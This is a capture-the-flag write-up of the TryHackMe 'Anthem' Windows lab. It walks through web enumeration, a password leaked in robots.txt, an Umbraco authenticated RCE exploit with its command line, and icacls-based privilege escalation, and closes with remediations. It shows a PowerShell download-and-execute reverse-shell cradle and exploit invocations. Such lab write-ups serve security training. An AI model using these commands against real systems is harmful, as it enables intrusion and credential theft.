# TryHackMe — Anthem

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Windows Server 2019 |
| **Date** | 2026-12-06 |
| **Skills** | Web enumeration, credentials in `robots.txt`, deriving a username from a poem, Umbraco authenticated RCE (CVE-2019-9053 class), AMSI bypass reasoning, `icacls` permission abuse |

> Flags and passwords are redacted, following TryHackMe's write-up guidelines.

## Summary

1. The web host runs the **Umbraco** CMS. Reading the blog, `robots.txt` leaks the admin password, and a post's poem ("Solomon Grundy") reveals the admin's name, giving the login `SG@anthem.com` (the email pattern = the person's initials, learned from Jane Doe's post).
2. Umbraco 7.15.4 has an authenticated RCE through the XSLT visualiser. A robust exploit (`49488.py`) gives command execution as `iis apppool\anthem` and returns output.
3. The admin password is **reused** for Windows, so RDP as `SG` works directly.
4. SG has no useful privileges, but a hidden `C:\backup` folder grants SG **full control** (`icacls`). It holds `restore.txt` with the **Administrator** password.
5. RDP as Administrator yields root.txt. The four "recon" flags are scattered across the site's pages, metadata and source files.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -Pn -oN ports.txt <TARGET>
```

```
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ms-wbt-server
```

```bash
sudo nmap -p 80,3389 -sV -sC -Pn -oN serveis.txt <TARGET>
```

```
80/tcp   open  http          Microsoft HTTPAPI httpd 2.0
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|   Product_Version: 10.0.17763
```

Windows Server 2019, web + RDP. `-Pn` because Windows blocks ICMP.

> This box dropped repeatedly during the session — ports flipping to `filtered` while `tun0` stayed up and the host stopped answering. Each time it was the machine, not the VPN; a restart (and a new IP) fixed it. Worth budgeting for on unstable rooms.

## 2. Web enumeration

```bash
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt -x asp,aspx,html,txt -o web.txt
```

Key hits: `/umbraco` (a login panel), `authors`, `categories`, `blog`, `robots.txt`, `sitemap`, `rss`.

**`/umbraco`** is the backoffice of the **Umbraco** CMS (.NET, as expected on IIS).

Reading the blog gives the raw material for the login:

- A post by **Jane Doe** contains her email, `JD@anthem.com` — so the email pattern is **the person's initials @anthem.com**.
- `robots.txt` leaks a password on its own line:

```
<redacted>

User-agent: *
Disallow: /umbraco/
...
```

- A second post, *"A cheers to our IT department"* by James Orchard Halliwell, praises "our beloved admin" and includes a poem. The poem is **"Solomon Grundy"** — that is the admin's name. Applying the initials pattern: **`SG@anthem.com`**.

**Dead end:** I tried `JD@anthem.com`, `JOH@anthem.com` and `admin@anthem.com` first. The poem was the intended clue to the admin's identity; `SG@anthem.com` with the leaked password logged in.

## 3. Umbraco authenticated RCE

The panel reports **Umbraco 7.15.4**.

```bash
searchsploit umbraco
```

Two candidates are authenticated RCE for 7.12.4 (close enough on the 7.x branch). I started with `46153.py` but it fires the payload without returning output and silently failed to trigger the XSLT. The improved version **`49488.py`** (by noraj) takes credentials as arguments and prints the command output, so you can confirm execution:

```bash
python3 49488.py -u 'SG@anthem.com' -p '<redacted>' -i 'http://<TARGET>' -c 'whoami'
```

```
iis apppool\anthem
```

Command execution confirmed, as the IIS application pool service account.

### The AMSI wall

The plan was a PowerShell reverse shell. Every variant was blocked:

- Nishang's `Invoke-PowerShellTcp` downloaded via `IEX(New-Object Net.WebClient).downloadString(...)` — the HTTP server logged the GET, but no shell returned.
- A base64 `-enc` one-liner returned the decisive error:

```
This script contains malicious content and has been blocked by your antivirus software.
ScriptContainedMaliciousContent
```

**That is AMSI.** On a modern Windows host, PowerShell submits code to the Antimalware Scan Interface at execution time. Base64 defeats the on-disk *signature* but not the in-memory *scan* — the decoded script is caught anyway.

**The lesson, and the pivot:** I already had command execution *with output*. A reverse shell was never required to progress. Using the exploit's `-c`/`-a` directly:

```bash
python3 49488.py ... -c 'powershell' -a 'Get-ChildItem C:/Users'
```

**Dead end:** passing Windows paths with backslashes (`C:\Users\...`) broke the XSLT with `Unrecognized escape sequence` — `\U` is read as an escape. Forward slashes (`C:/Users`) work fine in Windows paths and avoid it.

## 4. Lateral move — password reuse

`Get-ChildItem C:/Users` shows a real user **SG**, but `iis apppool\anthem` cannot read SG's desktop (`Access denied`).

The admin password from `robots.txt` is **reused** for the Windows account. Since SG is in `Remote Desktop Users`, RDP works:

```bash
xfreerdp /v:<TARGET> /u:SG /p:'<redacted>' /cert:ignore
```

**Note to self:** I had suggested RDP much earlier and then talked the user out of it, reasoning that a web-panel password need not match a Windows password. On this box it *did* — password reuse. The user's instinct was right; my general rule did not hold here. Try the cheap thing before ruling it out.

## 5. Privilege escalation — icacls on a hidden folder

As SG:

```
PS C:\Users\SG> whoami /priv
SeChangeNotifyPrivilege        Enabled
SeIncreaseWorkingSetPrivilege  Disabled
```

Nothing. `whoami /groups` — not an Administrator. `systeminfo` — Server 2019 with 8 hotfixes, so missing-patch exploits are out.

The find is a **hidden folder at the root of C:**:

```
PS C:\Users\SG> Get-ChildItem C:\ -Force
d--h--   backup
```

```
PS C:\Users\SG> Get-Content C:\backup\restore.txt
Access to the path 'C:\backup\restore.txt' is denied.
```

Denied — but check *who owns the permissions*:

```
PS C:\Users\SG> icacls C:\backup
C:\backup  ...
           WIN-...\SG:(I)(F)
```

**`(F)` = Full control for SG.** A non-admin user with full control over a folder they are not meant to read is a misconfiguration: full control includes the right to grant yourself read.

```
PS C:\Users\SG> icacls C:\backup\restore.txt /grant SG:F
PS C:\Users\SG> Get-Content C:\backup\restore.txt
<redacted>
```

The file holds the **Administrator** password.

```bash
xfreerdp /v:<TARGET> /u:administrator /p:'<redacted>' /cert:ignore
```

```
C:\Users\Administrator> type C:\Users\Administrator\Desktop\root.txt
<redacted>
```

## 6. The four recon flags

The first task's four flags are hidden across the site. The `sitemap` lists every page, including ones not in the menu (`/authors/jane-doe/`, `/archive/we-are-hiring/`):

| Flag | Location |
|---|---|
| 1 | metadata of the `we-are-hiring` post |
| 2 | a file under `C:\inetpub\wwwroot` (a theme's `SearchBox.cshtml`) — found once admin |
| 3 | Jane Doe's author page |
| 4 | the James Orchard Halliwell post |

Flag 2 is not on any published page. As Administrator, a content search of the web root finds every flag at once, each in its source file:

```powershell
Get-ChildItem C:\inetpub\wwwroot -Recurse -File | Select-String -Pattern "THM{"
```

This single command would have replaced the whole manual hunt through pages and metadata — flag 2 turned out to live in a theme's `SearchBox.cshtml`.

## Attack chain

```
nmap -Pn → 80 (IIS/Umbraco) + 3389 (RDP)
     → gobuster → /umbraco, blog, robots.txt, sitemap
     → robots.txt leaks admin password; "Solomon Grundy" poem = admin name
     → initials pattern (from Jane Doe's email) → SG@anthem.com
     → Umbraco 7.15.4 authenticated RCE (49488.py) → iis apppool\anthem
     → AMSI blocks every reverse shell; use command-exec with output instead
     → password reused → RDP as SG
     → whoami/priv, groups, systeminfo: nothing
     → C:\backup (hidden) → icacls: SG has (F) → grant self read → restore.txt = admin password
     → RDP as Administrator → root.txt
     → 4 recon flags across pages/metadata/wwwroot (Select-String for the last)
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Admin password written in `robots.txt` | Never store secrets in web-served files; `robots.txt` is public by design |
| Admin's name and email pattern leaked in blog content | Content review; do not seed usernames into public posts |
| Umbraco 7.15.4, unpatched authenticated RCE | Update Umbraco; restrict backoffice access |
| Web-panel password reused for the Windows account | Unique credentials per system; never reuse |
| `C:\backup` grants a standard user full control | Fix ACLs: backups readable only by Administrators (`icacls` audit) |
| The Administrator password sits in a plaintext backup file | Secrets belong in a vault, never a `restore.txt` |

## Lessons learned

- **Read the blog like an attacker.** The password was in `robots.txt`; the admin's name was hidden in a poem; the email format came from another author's post.
- **The `sitemap` lists pages the menu hides.** It revealed the per-author and per-post URLs where flags lived.
- **Umbraco's XSLT visualiser is authenticated RCE.** Pick the exploit variant that returns output (`49488.py`), so you can see whether execution worked instead of guessing.
- **Forward slashes avoid the `\U` escape-sequence break** when passing Windows paths into the XSLT payload.
- **AMSI blocks PowerShell reverse shells at runtime**, base64 included — it scans the decoded code in memory, not just the file. "ScriptContainedMaliciousContent" is the tell.
- **You do not always need a shell.** Command execution with output was enough to enumerate and escalate; fighting AMSI for an interactive shell was wasted effort.
- **Try the cheap option before ruling it out.** RDP with the found password worked because of password reuse; I had dismissed it on a general rule that did not apply here.
- **`icacls` is the Windows privesc check for file permissions.** A standard user with `(F)` on a folder they should not read is the whole escalation.
- **`Select-String -Pattern` is `grep` for PowerShell** — the way to sweep the web root for leftover flags or secrets once you are admin.
